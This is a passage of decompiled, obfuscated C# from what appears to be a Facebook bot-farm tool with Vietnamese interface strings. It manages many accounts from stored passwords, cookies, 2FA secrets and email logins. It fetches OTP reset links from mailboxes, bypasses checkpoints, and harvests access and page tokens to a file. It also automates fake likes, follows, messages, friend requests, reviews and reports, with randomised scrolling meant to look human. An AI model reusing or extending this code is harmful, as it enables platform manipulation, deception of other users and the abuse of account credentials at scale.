							a00DA00E_0.F13AE93C(E638E032.random_0.Next(100, 300));
							a00DA00E_0.method_41(2, 3);
						}
						if (a00DA00E_0.method_13() != text2)
						{
							a00DA00E_0.method_15();
							a00DA00E_0.method_41(2, 3);
						}
					}
					int num7 = E638E032.random_0.Next(int_9, int_10 + 1);
					int tickCount = Environment.TickCount;
					int num8 = 1;
					do
					{
						num8 = ((E638E032.random_0.Next(1, 1000) % 5 != 0) ? 1 : (-1));
						a00DA00E_0.F13AE93C(num8 * E638E032.random_0.Next(100, 300));
						a00DA00E_0.method_41(2, 3);
					}
					while (Environment.TickCount - tickCount < num7 * 1000);
					continue;
				}
				return -2;
			}
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(a00DA00E_0, exception_, "HDSearchGoogle");
			result = -1;
		}
		return result;
	}

	private int method_13(int int_3, string string_2, A00DA00E E20599B6, List<string> list_5, int E416A43F, int int_4, int C2046DAD, int int_5, int int_6, int int_7, bool bool_6, string string_3)
	{
		int result = 0;
		try
		{
			int num = E638E032.random_0.Next(E416A43F, int_4 + 1);
			for (int i = 0; i < num; i++)
			{
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({i + 1}/{num})...");
				if (list_5.Count == 0)
				{
					break;
				}
				string text = list_5[E638E032.random_0.Next(0, list_5.Count)];
				list_5.Remove(text);
				if (!E20599B6.method_3())
				{
					E20599B6.F30895BC();
					if (text.Contains("facebook.com"))
					{
						E20599B6.method_14(text);
						E20599B6.method_40(2.0);
						E20599B6.method_19("a[href*=\"l.facebook.com\"]");
					}
					else
					{
						E20599B6.method_14(text);
					}
					int count = E20599B6.EC2DDB08.WindowHandles.Count;
					if (count > 1)
					{
						E20599B6.method_39();
					}
					int num2 = E638E032.random_0.Next(C2046DAD, int_5 + 1);
					int num3 = Convert.ToInt32(E20599B6.method_16("var count=0; document.querySelectorAll('a').forEach(e=>{if(e.getAttribute('href')!=null && e.getAttribute('href')!='') count++}); return count+''").ToString());
					for (int j = 0; j < num2; j++)
					{
						if (num3 == 0)
						{
							break;
						}
						int num4 = E638E032.random_0.Next(1, num3 + 1);
						E20599B6.method_30("a|" + num4);
						E20599B6.method_41(2, 3);
						E20599B6.F51C9FAA("a|" + num4);
						E20599B6.method_40(3.0);
						if (E20599B6.EC2DDB08.WindowHandles.Count > count)
						{
							E20599B6.method_39();
						}
						int num5 = E638E032.random_0.Next(1, 3);
						for (int k = 0; k < num5; k++)
						{
							E20599B6.F13AE93C(E638E032.random_0.Next(100, 300));
							E20599B6.method_41(2, 3);
						}
						if (E20599B6.EC2DDB08.WindowHandles.Count == 1)
						{
							if (E20599B6.method_13() != text)
							{
								E20599B6.method_15();
								E20599B6.method_41(2, 3);
							}
						}
						else if (E20599B6.EC2DDB08.WindowHandles.Count > count)
						{
							E20599B6.EC2DDB08.Close();
							E20599B6.method_39();
						}
					}
					int num6 = E638E032.random_0.Next(int_6, int_7 + 1);
					if (bool_6)
					{
						int tickCount = Environment.TickCount;
						int num7 = 1;
						do
						{
							num7 = ((E638E032.random_0.Next(1, 1000) % 6 != 0) ? 1 : (-1));
							E20599B6.F13AE93C(num7 * E638E032.random_0.Next(100, 300));
							E20599B6.method_41(2, 3);
						}
						while (Environment.TickCount - tickCount < num6 * 1000);
					}
					else
					{
						E20599B6.method_40(num6);
					}
					continue;
				}
				return -2;
			}
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(E20599B6, exception_, "HDSearchGoogle");
			result = -1;
		}
		return result;
	}

	private void E8BB5A9B(int F026CF29, int int_3, string string_2, GClass8 FE08F206)
	{
		if (FE08F206 == null)
		{
			FE08F206 = new GClass8();
		}
		int c3BA2A8E = 0;
		if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGioiHanThoiGianChayTaiKhoan"))
		{
			c3BA2A8E = E638E032.random_0.Next(GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayTaiKhoanFrom"), GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayTaiKhoanTo") + 1);
		}
		D49647B7 d49647B = new D49647B7(Thread.CurrentThread, c3BA2A8E);
		string string_3 = "";
		A00DA00E a00DA00E = null;
		int num = 0;
		string string_4 = "";
		int int_4 = 0;
		A00DA00E a00DA00E2 = new A00DA00E();
		a00DA00E2.Boolean_2 = true;
		a00DA00E2.Point_0 = GClass6.A9BF321D(5, 2);
		a00DA00E2.Point_1 = new Point(-2000, 0);
		a00DA00E2.Boolean_3 = true;
		a00DA00E2.A993D784 = "data:,";
		A00DA00E a00DA00E3 = a00DA00E2;
		Class11 EAAA = null;
		Class10 class10_ = null;
		GClass4 gclass4_ = null;
		A33C3A1C AB38119B = null;
		bool flag = false;
		bool flag2 = false;
		string text = "";
		int int_5 = 0;
		int num2 = 0;
		bool flag3 = false;
		string text2 = "";
		string text3 = "";
		int int_6 = -1;
		int int_7 = -1;
		string text4 = "";
		string string_5 = "";
		string string_6 = "";
		string F49BA = "";
		string string_7 = "";
		string A28D = "";
		string string_8 = "";
		string text5 = "";
		string string_9 = "";
		string string_10 = "";
		string string_11 = "";
		string string_12 = "";
		string F539BB0C = "";
		string B8231F = "";
		int C6B = -1;
		int BF15BB = -1;
		int int_8 = -1;
		int int_9 = -1;
		int num3 = -1;
		string text6 = "";
		int int_10 = -1;
		string text7 = "";
		string string_13 = "";
		string text8 = "";
		string text9 = "";
		string text10 = method_132(F026CF29, "cUid");
		string text11 = method_132(F026CF29, "cId");
		string text12 = method_132(F026CF29, "cEmail");
		string text13 = method_132(F026CF29, "cPassMail");
		string string_14 = method_132(F026CF29, "cOAuth2");
		string text14 = method_132(F026CF29, "cMailRecovery");
		string string_15 = method_132(F026CF29, "cPassMailRecovery");
		string string_16 = method_132(F026CF29, "cFa2");
		string text15 = method_132(F026CF29, "cPassword");
		string text16 = method_132(F026CF29, "cCookies");
		string text17 = method_132(F026CF29, "cToken");
		if (text10 == "")
		{
			text10 = Regex.Match(text16, "c_user=(\\d+)").Groups[1].Value;
			A5325FBA(F026CF29, "cUid", text10, "uid");
		}
		if (text10.Trim() != text10)
		{
			text10 = text10.Trim();
			A5325FBA(F026CF29, "cUid", text10, "uid");
		}
		try
		{
			if (FE08F206.method_5("Interact") && GClass21.smethod_0("configInteractGeneral").method_5("ckbCheckLiveUid") && GClass6.IsUid(text10) && ADBF772A.smethod_5(text10).StartsWith("0|"))
			{
				method_123(F026CF29, GClass18.EB2AF72C("Tài khoản Die!"));
				method_124(F026CF29, "Die");
				num2 = 1;
			}
			else if (E638E032.smethod_3())
			{
				method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã dừng!"));
				num2 = 1;
			}
			else if (!D98E5B22(F026CF29, ref string_3, ref int_4, ref string_4, ref EAAA, ref class10_, ref gclass4_, ref AB38119B))
			{
				if (E638E032.smethod_3())
				{
					method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã dừng!"));
				}
				num2 = 1;
			}
			else if (E638E032.smethod_3())
			{
				method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã dừng!"));
				num2 = 1;
			}
			else
			{
				try
				{
					string text18;
					if (method_15(F026CF29, string_4, FE08F206, string_3, int_4))
					{
						num2 = 1;
					}
					else
					{
						text18 = "";
						if (!FE08F206.method_5("RecoverPass"))
						{
							goto IL_0528;
						}
						int num4 = 0;
						while (true)
						{
							if (num4 < 2)
							{
								method_123(F026CF29, string_4 + "Gư\u0309i yêu câ\u0300u khôi phục mật khẩu...");
								string text19 = method_17(F026CF29, string_4, int_3, FE08F206, text12, string_3, int_4);
								if (text19 != "true")
								{
									if (text19 != "")
									{
										method_123(F026CF29, string_4 + text19);
									}
									num2 = 1;
									break;
								}
								method_123(F026CF29, string_4 + "Get otp...");
								text18 = F2AFC01F.GetOtpFromEmail(2, text12, text13, string_14, 60, text10, "");
								if (text18 == "fail")
								{
									text18 = method_53(a00DA00E3, F026CF29, 2);
									if (text18 == "fail")
									{
										method_123(F026CF29, string_4 + "Không thể kết nối mail!");
										num2 = 1;
										break;
									}
								}
								if (!text18.StartsWith("https"))
								{
									num4++;
									continue;
								}
							}
							if (text18 == "" || !text18.StartsWith("https"))
							{
								method_123(F026CF29, string_4 + "Không lấy được otp!");
								num2 = 1;
								break;
							}
							method_123(F026CF29, string_4 + "Get otp thành công!");
							goto IL_0528;
						}
					}
					goto end_IL_03a2;
					IL_13c7:
					if (flag)
					{
						goto IL_1432;
					}
					if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
					{
						text16 = a00DA00E.method_35();
						A5325FBA(F026CF29, "cCookies", text16, "cookie1", bool_6: false);
					}
					method_134(F026CF29, 1);
					method_75(a00DA00E, text10, 1);
					num2 = 1;
					goto end_IL_03a2;
					IL_135b:
					string text20;
					if (text20.Contains("Invalid username or password") || text20.Contains("Your password was changed") || text20.Contains("Tên người dùng hoặc mật khẩu không hợp lệ"))
					{
						method_124(F026CF29, "Changed pass");
					}
					method_123(F026CF29, string_4 + text20);
					goto IL_13c7;
					IL_0cbe:
					bool flag4 = false;
					if (!(a00DA00E.String_1.Trim() != ""))
					{
						goto IL_0e0b;
					}
					a00DA00E.method_55();
					string text21;
					num = a00DA00E.D2B02E36(text21);
					switch (num)
					{
					case -3:
						a00DA00E.GEnum2_0 = GEnum2.A63A5505;
						goto end_IL_03a2;
					case -2:
						a00DA00E.GEnum2_0 = GEnum2.const_1;
						goto end_IL_03a2;
					case 1:
						flag = true;
						a00DA00E.bool_8 = true;
						goto IL_0e0b;
					case 2:
						break;
					default:
						goto IL_0e0b;
					}
					a00DA00E.GEnum2_0 = GEnum2.E0B2481F;
					if (flag2 = !GClass6.IsUid(text10))
					{
						text = text10;
						text10 = a00DA00E.method_36();
						A5325FBA(F026CF29, "cUid", text10, "uid");
					}
					if (FE08F206.method_5("Unlock956") || FE08F206.method_5("Unlock282"))
					{
						flag4 = true;
						goto IL_1432;
					}
					if (method_50(a00DA00E, F026CF29, string_4))
					{
						flag = true;
						a00DA00E.bool_8 = true;
						goto IL_0e0b;
					}
					if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
					{
						text16 = a00DA00E.method_35();
						A5325FBA(F026CF29, "cCookies", text16, "cookie1", bool_6: false);
					}
					num2 = 1;
					goto end_IL_03a2;
					IL_0e0b:
					if (flag)
					{
						goto IL_13c7;
					}
					int num5 = GClass21.smethod_0("configInteractGeneral").method_4("typeLogin");
					switch (num5)
					{
					case 1:
						method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng email|pass..."));
						goto default;
					case 2:
					case 3:
						method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng cookie..."));
						goto default;
					case 0:
						method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng uid|pass..."));
						goto default;
					default:
					{
						text20 = a00DA00E.method_123(num5, text21);
						int num6;
						if (num5 != 3)
						{
							num6 = 0;
						}
						else
						{
							List<string> list = new List<string>();
							list.Add("1");
							list.Add("2");
							list.Add("8");
							num6 = ((!list.Contains(text20)) ? 1 : 0);
						}
						if (num6 == 0)
						{
							break;
						}
						num5 = 0;
						int num7 = 0;
						int num8 = 0;
						goto case 0;
					}
					}
					string text22 = text20;
					string text23 = text22;
					uint num9 = Class145.AE114F16(text23);
					if (num9 > 890022063)
					{
						if (num9 <= 1024243015)
						{
							if (num9 <= 923577301)
							{
								if (num9 != 906799682)
								{
									if (num9 != 923577301 || !(text23 == "2"))
									{
										goto IL_135b;
									}
									a00DA00E.GEnum2_0 = GEnum2.E0B2481F;
									if (flag2 = !GClass6.IsUid(text10))
									{
										text = text10;
										text10 = a00DA00E.method_36();
										C68154AC.smethod_9(text11, "uid", text10);
										method_127(F026CF29, "cUid", text10);
									}
									if (FE08F206.method_5("Unlock956") || FE08F206.method_5("Unlock282"))
									{
										flag4 = true;
										goto IL_1432;
									}
									if (method_50(a00DA00E, F026CF29, string_4))
									{
										flag = true;
										a00DA00E.bool_8 = true;
									}
								}
								else
								{
									if (!(text23 == "3"))
									{
										goto IL_135b;
									}
									if (num5 != 2)
									{
										method_123(F026CF29, string_4 + GClass18.EB2AF72C("Không có 2fa!"));
									}
									else
									{
										flag = true;
										a00DA00E.bool_8 = true;
									}
								}
							}
							else if (num9 != 1007465396)
							{
								if (num9 != 1024243015 || !(text23 == "8"))
								{
									goto IL_135b;
								}
								method_124(F026CF29, "Live");
								method_134(F026CF29, 2);
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
								{
									text16 = a00DA00E.method_35();
									if (text16 != "")
									{
										A5325FBA(F026CF29, "cCookies", text16, "cookie1");
									}
								}
								method_123(F026CF29, string_4 + "Account Novery!");
							}
							else
							{
								if (!(text23 == "9"))
								{
									goto IL_135b;
								}
								method_123(F026CF29, string_4 + "Facebook block login!");
							}
						}
						else if (num9 <= 2166136261u)
						{
							if (num9 != 1314221109)
							{
								if (num9 != 2166136261u || text23 == null || text23.Length != 0)
								{
									goto IL_135b;
								}
								if (a00DA00E.method_3())
								{
									a00DA00E.GEnum2_0 = GEnum2.const_1;
								}
							}
							else
							{
								if (!(text23 == "captcha"))
								{
									goto IL_135b;
								}
								method_123(F026CF29, string_4 + "Login fail (captcha)!");
							}
						}
						else if (num9 != 2364708844u)
						{
							if (num9 != 2517938561u || !(text23 == "vhh"))
							{
								goto IL_135b;
							}
							method_123(F026CF29, string_4 + "Vô hiệu hóa!");
							method_124(F026CF29, "Checkpoint: vhh");
						}
						else
						{
							if (!(text23 == "21"))
							{
								goto IL_135b;
							}
							method_123(F026CF29, string_4 + "Checkpoint: login - block");
							method_124(F026CF29, "Checkpoint: login - block");
						}
						goto IL_13c7;
					}
					if (num9 > 806133968)
					{
						if (num9 <= 856466825)
						{
							if (num9 != 822911587)
							{
								if (num9 != 856466825 || !(text23 == "6"))
								{
									goto IL_135b;
								}
								method_123(F026CF29, string_4 + GClass18.EB2AF72C("Mã 2fa không đúng!"));
							}
							else
							{
								if (!(text23 == "4"))
								{
									goto IL_135b;
								}
								method_123(F026CF29, string_4 + GClass18.EB2AF72C("Tài khoản không đúng!"));
								method_124(F026CF29, "Changed pass");
							}
						}
						else if (num9 != 873244444)
						{
							if (num9 != 890022063 || !(text23 == "0"))
							{
								goto IL_135b;
							}
							method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhập thất bại!"));
						}
						else
						{
							if (!(text23 == "1"))
							{
								goto IL_135b;
							}
							flag = true;
							a00DA00E.bool_8 = true;
						}
						goto IL_13c7;
					}
					if (num9 == 365759422)
					{
						if (!(text23 == "-2"))
						{
							goto IL_135b;
						}
						a00DA00E.GEnum2_0 = GEnum2.const_1;
						goto IL_13c7;
					}
					if (num9 != 382537041)
					{
						if (num9 != 806133968 || !(text23 == "5"))
						{
							goto IL_135b;
						}
						method_123(F026CF29, string_4 + GClass18.EB2AF72C("Mật khẩu không đúng!"));
						method_124(F026CF29, "Changed pass");
						goto IL_13c7;
					}
					if (!(text23 == "-3"))
					{
						goto IL_135b;
					}
					a00DA00E.GEnum2_0 = GEnum2.A63A5505;
					goto end_IL_03a2;
					IL_1432:
					if (FE08F206.method_5("Unlock956") || FE08F206.method_5("Unlock282"))
					{
						if (flag4)
						{
							a00DA00E.GEnum2_0 = GEnum2.const_0;
							bool flag5;
							if (flag5 = method_50(a00DA00E, F026CF29, string_4, FE08F206))
							{
								method_124(F026CF29, "Live");
								method_123(F026CF29, "Unlock checkpoint success!");
							}
							method_134(F026CF29, (!flag5) ? 1 : 2);
						}
						else if (flag)
						{
							method_124(F026CF29, "Live");
							method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p tha\u0300nh công!"));
							method_134(F026CF29, 2);
						}
						if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
						{
							text16 = a00DA00E.method_35();
							if (text16 != "")
							{
								A5325FBA(F026CF29, "cCookies", text16, "cookie1");
							}
						}
						num2 = 1;
					}
					else
					{
						a00DA00E.method_54();
						method_124(F026CF29, "Live");
						method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p tha\u0300nh công!"));
						method_134(F026CF29, 2);
						if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbDontSaveBrowser"))
						{
							a00DA00E.EC39B39B("SaveLoginInfo");
						}
						if (a00DA00E.C3250D05() == 1 && a00DA00E.method_28("[role=\"dialog\"] [aria-label=\"[object Object]\"]"))
						{
							a00DA00E.FB967934("[role=\"dialog\"] [aria-label=\"[object Object]\"]");
						}
						if (!a00DA00E.method_28("[href=\"/\"]"))
						{
							a00DA00E.method_55();
							if (a00DA00E.method_13().Contains("facebook.com/si/actor_experience/actor_gateway") && a00DA00E.method_28("[data-nt=\"NT:IMAGE\"]", 15.0))
							{
								a00DA00E.FB967934("[data-nt=\"NT:IMAGE\"]");
								a00DA00E.method_40(2.0);
							}
							if (a00DA00E.method_28("[data-cookiebanner=\"accept_button\"]"))
							{
								a00DA00E.FB967934("[data-cookiebanner=\"accept_button\"]");
							}
							if (a00DA00E.C3250D05() == 2 && a00DA00E.method_28("[href^=\"/a/preferences.php?fast_switch_site\"]"))
							{
								a00DA00E.DA3199A8(0, "[href^=\"/a/preferences.php?fast_switch_site\"]");
							}
							if (a00DA00E.method_13().StartsWith("https://free.facebook.com/") || a00DA00E.method_28("[href^=\"/upsell/advanced_upsell/in_line\"]"))
							{
								a00DA00E.DA3199A8(0, "[href^=\"/upsell/advanced_upsell/in_line\"]");
								a00DA00E.DA3199A8(5, "#upsell_upgrade_confirm_button");
							}
						}
						if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text16 == "")
						{
							text16 = a00DA00E.method_35();
							A5325FBA(F026CF29, "cCookies", text16, "cookie1", bool_6: false);
						}
						if (flag2 = !GClass6.IsUid(text10))
						{
							text = text10;
							text10 = a00DA00E.method_36();
							C68154AC.smethod_9(text11, "uid", text10);
							method_127(F026CF29, "cUid", text10);
						}
						E3BE3D1D(a00DA00E);
						if (FE08F206.method_5("GetPageProfile"))
						{
							List<string> list2 = new List<string>();
							if (GClass21.smethod_0("configGetPageProfile").method_4("cbbGetToken") == 0)
							{
								if (!text17.StartsWith("EAAG") || !ADBF772A.smethod_7(text16, text17, "", string_3, int_4))
								{
									method_123(F026CF29, string_4 + "Get token...");
									text17 = a00DA00E.C1037035();
									if (text17.StartsWith("EAAG"))
									{
										A5325FBA(F026CF29, "cToken", text17, "token");
									}
								}
							}
							else if (!text17.StartsWith("EAAAAU") || !ADBF772A.smethod_7(text16, text17, "", string_3, int_4))
							{
								method_123(F026CF29, string_4 + "Get token...");
								text17 = GClass6.F402CBA6(text10, text15, string_16, string_3, int_4);
								if (text17.StartsWith("EAAAAU"))
								{
									text17 = text17.Split('|')[0];
									A5325FBA(F026CF29, "cToken", text17, "token");
								}
							}
							if (text17 == "")
							{
								method_123(F026CF29, string_4 + "Không lấy được token!");
								num2 = 1;
							}
							else
							{
								method_123(F026CF29, string_4 + "Get Page Profile...");
								string string_17 = "[{\"name\":\"token\", \"value\":\"" + text17 + "\", \"type\":\"text\"}]";
								string json = a00DA00E.EC39B39B("GetPageProfile2", string_17);
								JArray jArray = JArray.Parse(json);
								foreach (JToken item in jArray)
								{
									try
									{
										if (item["id"]!.ToString() != "")
										{
											list2.Add(item["id"]?.ToString() + "|" + item["token"]);
										}
									}
									catch (Exception)
									{
									}
								}
								if (list2.Count > 0)
								{
									lock (AD8F2B89)
									{
										AD8F2B89.AddRange(list2);
										File.AppendAllLines("pageprofile.txt", list2);
									}
								}
								method_123(F026CF29, string_4 + $"Get Page Profile: {list2.Count}!");
								num2 = 1;
							}
						}
						else if (FE08F206.method_5("BackupGroup"))
						{
							method_123(F026CF29, string_4 + "Backup group...");
							List<string> list3 = a00DA00E.B79CE921(GClass21.smethod_0("configBackupGroup").method_5("ckbCheckNhomKiemDuyet"));
							File.WriteAllLines(GClass21.smethod_0("configBackupGroup").method_1("txtFolderPath") + "\\backupgroup\\" + text10 + ".txt", list3);
							method_123(F026CF29, string_4 + $"Backup group success: {list3.Count}!");
							A5325FBA(F026CF29, "cGroup", list3.Count.ToString(), "groups");
							num2 = 1;
						}
						else if (FE08F206.method_5("OpenBrowser"))
						{
							method_14(F026CF29, string_4, a00DA00E);
							method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đăng nhâ\u0323p tha\u0300nh công!"));
							num2 = 1;
						}
						else
						{
							if (GClass21.smethod_0("configInteractGeneral").method_5("ckbDisableChatSettings") || a00DA00E.C3250D05() == 1)
							{
								a00DA00E.method_75();
							}
							if (GClass21.smethod_0("configInteractGeneral").method_5("ckbCapNhatThongTin") && GClass21.smethod_0("configInteractGeneral").method_5("ckbCapNhatThongTinTruocKhiTuongTac"))
							{
								method_123(F026CF29, string_4 + GClass18.EB2AF72C("Cập nhật thông tin..."));
								method_117(a00DA00E, F026CF29, string_3, int_4);
							}
							DataTable dataTable = Class144.smethod_7(string_2);
							string text24 = "";
							string text25 = "";
							DataTable dataTable2 = new DataTable();
							string text26 = Class144.CF03F09A(string_2);
							GClass8 gClass = new GClass8(text26, bool_0: true);
							int num10 = gClass.method_4("cbbCountAction");
							int num11 = gClass.method_4("nudCountActionFrom");
							int num12 = gClass.method_4("nudCountActionTo");
							bool flag6 = gClass.method_5("ckbRandomAction");
							int num13 = dataTable.Rows.Count;
							if (num10 == 1 && num11 <= num12)
							{
								num13 = E638E032.random_0.Next(num11, num12 + 1);
								if (num13 > dataTable.Rows.Count)
								{
									num13 = dataTable.Rows.Count;
								}
							}
							if (flag6)
							{
								dataTable = GClass6.DB244633(dataTable);
								dataTable = GClass6.DB244633(dataTable);
								dataTable = GClass6.DB244633(dataTable);
							}
							int num14 = 0;
							while (true)
							{
								if (num14 < num13)
								{
									if (E638E032.smethod_3())
									{
										method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đã dừng!"));
										num2 = 1;
										break;
									}
									try
									{
										text25 = dataTable.Rows[num14]["TenHanhDong"].ToString();
										text24 = dataTable.Rows[num14]["Id_HanhDong"].ToString();
										method_123(F026CF29, string_4 + GClass18.EB2AF72C("Đang") + " " + text25 + "...");
										dataTable2 = Class144.D0BE6D3D(text24);
										GClass8 gClass2 = new GClass8(dataTable2.Rows[0]["CauHinh"].ToString(), bool_0: true);
										try
										{
											GClass8 gClass3 = new GClass8();
											string text27 = dataTable2.Rows[0]["TenTuongTac"].ToString();
											string text28 = text27;
											num9 = Class145.AE114F16(text28);
											if (num9 <= 2117563667)
											{
												if (num9 <= 1467610808)
												{
													switch (num9)
													{
													case 111113161u:
														if (text28 == "HDDoiNgonNgu")
														{
															num = FF1DEE3C(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 80860474u:
														if (text28 == "HDUnlockProfile")
														{
															num = method_37(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 167896116u:
														if (text28 == "HDTuongTacBaiVietTuKhoa")
														{
															num = method_88(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 152310871u:
														if (text28 == "HDUpCover")
														{
															num = method_27(ref string_9, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 271171672u:
														if (text28 == "HDTruyCapWebsite")
														{
															num = method_13(F026CF29, string_4, a00DA00E, gClass2.method_3("txtLinkWeb"), gClass2.method_4("nudCountLinkFrom"), gClass2.method_4("nudCountLinkTo"), gClass2.method_4("nudCountLinkClickFrom"), gClass2.method_4("nudCountLinkClickTo"), gClass2.method_4("nudCountTimeScrollFrom"), gClass2.method_4("nudCountTimeScrollTo"), gClass2.method_5("ckbLuot"), text25);
														}
														break;
													case 170588456u:
														if (text28 == "HDShareBai")
														{
															num = F7AC3C12(ref C6B, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 327820411u:
														if (text28 == "HDBuffTinNhanProfile")
														{
															num = method_97(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 311671696u:
														if (text28 == "HDKetBanGoiY")
														{
															num = method_85(ref string_5, F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 275671526u:
														if (text28 == "HDReviewPage")
														{
															num = method_40(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 532292684u:
														if (text28 == "HDBuffLikeComment")
														{
															num = method_89(ref int_8, ref BF15BB, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 516966741u:
														if (text28 == "HDDangReel")
														{
															num = method_70(ref int_10, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 786238800u:
														if (text28 == "HDXemWatch")
														{
															num = method_81(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 614517095u:
														if (text28 == "HDReport")
														{
															num = method_95(F026CF29, string_4, a00DA00E, gClass2);
														}
														break;
													case 582938346u:
														if (text28 == "HDXemStory")
														{
															num = AB075890(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 935513960u:
														if (text28 == "HDMoiLikePage")
														{
															num = method_62(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 852508141u:
														if (text28 == "HDKetBanTepUid")
														{
															num = FB1D8A0F(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 1467610808u:
														if (text28 == "HDLinkToInstagram")
														{
															num = method_57(ref string_12, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
														}
														break;
													case 1411668073u:
														if (text28 == "HDChangeSoThich")
														{
															num = method_60(F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													case 1340375996u:
														if (text28 == "HDBatCheDoChuyenNghiep")
														{
															num = A0BC2A8D(ref string_13, F026CF29, string_4, a00DA00E, gClass2, text25);
														}
														break;
													}
												}
												else
												{
													if (num9 <= 1884305945)
													{
														switch (num9)
														{
														default:
															goto end_IL_1d1d;
														case 1529746060u:
															if (text28 == "HDReportPage")
															{
																num = method_96(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															goto end_IL_1d1d;
														case 1470935067u:
															if (text28 == "HDDangStatus")
															{
																num = A4280CAC(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
															}
															goto end_IL_1d1d;
														case 1653385921u:
															if (text28 == "HDNghiGiaiLao")
															{
																num = method_74(F026CF29, string_4, gClass2, text25);
															}
															goto end_IL_1d1d;
														case 1640113110u:
															if (text28 == "HDKetBanVoiBanCuaBanBe")
															{
																break;
															}
															goto end_IL_1d1d;
														case 1591506910u:
															if (text28 == "HDTuongTacNhomv2")
															{
																num = AB1C6ABB(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															goto end_IL_1d1d;
														case 1723758688u:
															if (text28 == "HDXoaBaiTuong")
															{
																num = method_64(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															goto end_IL_1d1d;
														case 1697418988u:
															if (text28 == "HDTimKiemGoogle")
															{
																num = A49C758C(F026CF29, string_4, a00DA00E, gClass2.method_3("txtTuKhoa"), gClass2.method_4("nudCountTuKhoaFrom"), gClass2.method_4("nudCountTuKhoaTo"), gClass2.method_4("nudCountPageFrom"), gClass2.method_4("nudCountPageTo"), gClass2.method_4("nudCountLinkClickFrom"), gClass2.method_4("nudCountLinkClickTo"), gClass2.method_4("nudCountTimeScrollFrom"), gClass2.method_4("nudCountTimeScrollTo"), text25);
															}
															goto end_IL_1d1d;
														case 1884305945u:
															if (text28 == "HDDocThongBao")
															{
																num = B89BA18E(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															goto end_IL_1d1d;
														case 1823818229u:
															if (text28 == "HDUpAvatar")
															{
																gClass3 = method_26(F026CF29, string_4, a00DA00E, gClass2, text25, text24);
																if (gClass3.method_5("success"))
																{
																	text5 = "Success";
																}
																else
																{
																	text5 = "Fail";
																	if (gClass3.method_1("error") != "")
																	{
																		text5 = "Fail (" + gClass3.method_1("error") + ")";
																	}
																}
															}
															goto end_IL_1d1d;
														case 1742384383u:
															if (text28 == "HDChangeTenPhu")
															{
																num = method_59(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															goto end_IL_1d1d;
														}
														goto IL_252a;
													}
													if (num9 <= 2004466602)
													{
														if (num9 <= 1952866892)
														{
															switch (num9)
															{
															default:
																goto end_IL_1d1d;
															case 1952866892u:
																if (text28 == "HDKetBanTheoTuKhoa")
																{
																	num = F10D7FAA(F026CF29, string_4, a00DA00E, gClass2, text25);
																}
																goto end_IL_1d1d;
															case 1906272025u:
																if (text28 == "HDKetBanVoiBanBeCuaUid")
																{
																	break;
																}
																goto end_IL_1d1d;
															}
															goto IL_252a;
														}
														switch (num9)
														{
														case 2004466602u:
															if (text28 == "HDDoiTen")
															{
																num = method_98(ref string_8, F026CF29, string_4, a00DA00E, gClass2, text25, text24);
																if (string_8 == "Success")
																{
																	string string_18 = ADBF772A.DB9EA99D(a00DA00E.method_36(), a00DA00E.String_9, a00DA00E.Int32_1);
																	A5325FBA(F026CF29, "cName", string_18, "name", bool_6: false);
																}
															}
															break;
														case 1999692336u:
															if (text28 == "HDVerify")
															{
																num = method_48(F026CF29, string_4, a00DA00E, gClass2);
															}
															break;
														case 1984335833u:
															if (text28 == "HDBaiVietBanBe")
															{
																num = method_92(F026CF29, string_4, a00DA00E, gClass2, text25);
															}
															break;
														}
													}
													else
													{
														switch (num9)
														{
														case 2065195933u:
															if (text28 == "HDBuffFollowLikePage")
															{
																num = method_91(ref int_7, F026CF29, string_4, a00DA00E, gClass2, text25, 1);
															}
															break;
														case 2030328732u:
															if (text28 == "HDOnOff2FA")
															{
